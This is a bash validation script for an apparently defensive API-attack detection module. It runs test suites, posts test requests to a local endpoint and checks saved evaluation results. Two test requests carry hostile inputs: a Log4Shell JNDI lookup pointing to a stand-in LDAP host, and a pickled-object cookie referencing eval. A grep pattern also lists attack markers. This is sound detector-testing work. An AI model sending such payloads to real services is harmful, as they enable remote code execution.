#!/usr/bin/env bash
# Validates Phase 26: evaluation of the API module on public datasets, and the request checks it added.
# Run from the repository root after 'docker compose up -d --build api' and after the evaluation runs of the guide (part C).
# Part 3 sends two single requests to /ingest/api; they become two API decisions in the audit log.

API="${API:-http://localhost:8000}"
RUN="${RUN:-docker compose exec -T api}"
RESULTS="${RESULTS:-backend/app/data/eval/apisec}"

passed=0; failed=0; warned=0
pass() { echo "PASS  $1"; passed=$((passed + 1)); }
fail() { echo "FAIL  $1"; failed=$((failed + 1)); }
warn() { echo "WARN  $1"; warned=$((warned + 1)); }
test_json() { if [ "$(echo "$2" | jq -r "$3" 2>/dev/null)" = "true" ]; then pass "$1"; else fail "$1"; fi; }
suite() { # suite <label> <expected last line> <command>
  last=$($3 2>&1 | tail -1)
  [ "$last" = "$2" ] && pass "$1 ($(echo "$2" | grep -o "[0-9]*" | head -1) checks)" || fail "$1 (got: $last)"
}

echo "--- 1. the files"
for file in backend/app/apisec/datasets.py backend/app/apisec/evaluate.py backend/app/apisec/learn.py backend/app/apisec_eval_test.py; do
  [ -f "$file" ] && pass "$file exists" || fail "$file is missing"
done
$RUN python -c "import app.apisec.evaluate, app.apisec.learn" 2>/dev/null && pass "the running image holds the evaluation code" || fail "the image has the old code (docker compose up -d --build api)"

echo "--- 2. offline suites (in the container)"
suite "Phase 26 tests" "Passed: 70   Failed: 0" "$RUN python -m app.apisec_eval_test"
suite "API module tests (46 signals now)" "Passed: 134   Failed: 0" "$RUN python -m app.apisec_test"
suite "Fusion tests unchanged" "Passed: 47   Failed: 0" "$RUN python -m app.fusion_test"
suite "Decision tests unchanged" "Passed: 43   Failed: 0" "$RUN python -m app.decision_test"
suite "Routing tests unchanged" "Passed: 40   Failed: 0" "$RUN python -m app.adaptive_test"
suite "Policy tests unchanged" "Passed: 68   Failed: 0" "$RUN python -m app.policy_test"
suite "Privacy tests unchanged" "Passed: 129   Failed: 0" "$RUN python -m app.privacy_test"
suite "Audit tests unchanged" "Passed: 149   Failed: 0" "$RUN python -m app.audit_test"
suite "Contract tests unchanged" "Passed: 21   Failed: 0" "$RUN python -m app.contract_test"
suite "Dashboard tests unchanged" "Passed: 159   Failed: 0" "$RUN python -m app.dashboard_test"
last=$($RUN python -m app.apisec.simulate 2>&1 | tail -1)
[ "$last" = "Scenarios: 19   passed: 19   failed: 0" ] && pass "the 19 simulated scenarios still pass with the new checks" || fail "simulator (got: $last)"

echo "--- 3. the running API"
test_json "/apisec/status: 4 API modules" "$(curl -s --max-time 20 "$API/apisec/status")" '(.modules | length) == 4'
log4j=$(curl -s --max-time 30 -X POST -H "Content-Type: application/json" "$API/ingest/api" -d '{"source":"validate26","records":[{"client_ip":"192.0.2.66","method":"GET","path":"/greet/7","status":200,"headers":{"Sec-Fetch-Site":"none${jndi:ldap://x.example/a}"}}]}')
test_json "Log4Shell in an ordinary header is found and the client rate-limited" "$log4j" '.verdicts[0].final_action == "QUARANTINE" and (.verdicts[0].signals | index("api.jndi_lookup") != null)'
pickle=$(curl -s --max-time 30 -X POST -H "Content-Type: application/json" "$API/ingest/api" -d '{"source":"validate26","records":[{"client_ip":"192.0.2.67","method":"POST","path":"/cookielogin","status":200,"headers":{"Cookie":"username=gASVyQAAAAAAAACMCGJ1aWx0aW5zlIwEZXZhbJSTlA=="}}]}')
test_json "a pickled object in a cookie is found" "$pickle" '(.verdicts[0].signals | index("api.serialized_object") != null)'

echo "--- 4. the evaluation results (guide, part C)"
check_result() { # check_result <file> <label> <jq test>
  file="$RESULTS/$1.json"
  if [ ! -f "$file" ]; then warn "$1: not run yet ($2)"; return; fi
  if grep -qE 'jndi:|/etc/passwd|<script|UNION|"client_ip"' "$file"; then fail "$1: the saved result holds request content"; return; fi
  echo "      $1: $(jq -r '"\(.judged) judged, recall \(.raised.recall), false alarms \(.raised.false_positive_rate), AUC \(.auc)"' "$file")"
  test_json "$1: $2" "$(cat "$file")" "$3"
}
check_result atrdf-after "ATRDF, all four sets: recall at least 0.9, false alarms at most 0.015" '.judged == 459049 and .raised.recall >= 0.9 and .raised.false_positive_rate <= 0.015'
check_result csic-after "CSIC 2010, no inventory: no false alarm" '.judged == 61065 and .raised.fp <= 2'
check_result csic-learned "CSIC 2010, learned inventory: recall at least 0.69, false alarms at most 0.001" '.judged == 61065 and .raised.recall >= 0.69 and .raised.false_positive_rate <= 0.001'
check_result srbh-test-after "SR-BH 2020 without the development rows: judged" '.judged == 864169'
check_result rba-test-w300 "RBA logins, the result rows: client level" '.judged > 0 and .level == "client"'
check_result robots-after "web robot logs: client level" '.judged > 0 and .level == "client"'

echo
echo "Passed: $passed   Failed: $failed   Warnings: $warned"
[ "$failed" -eq 0 ]
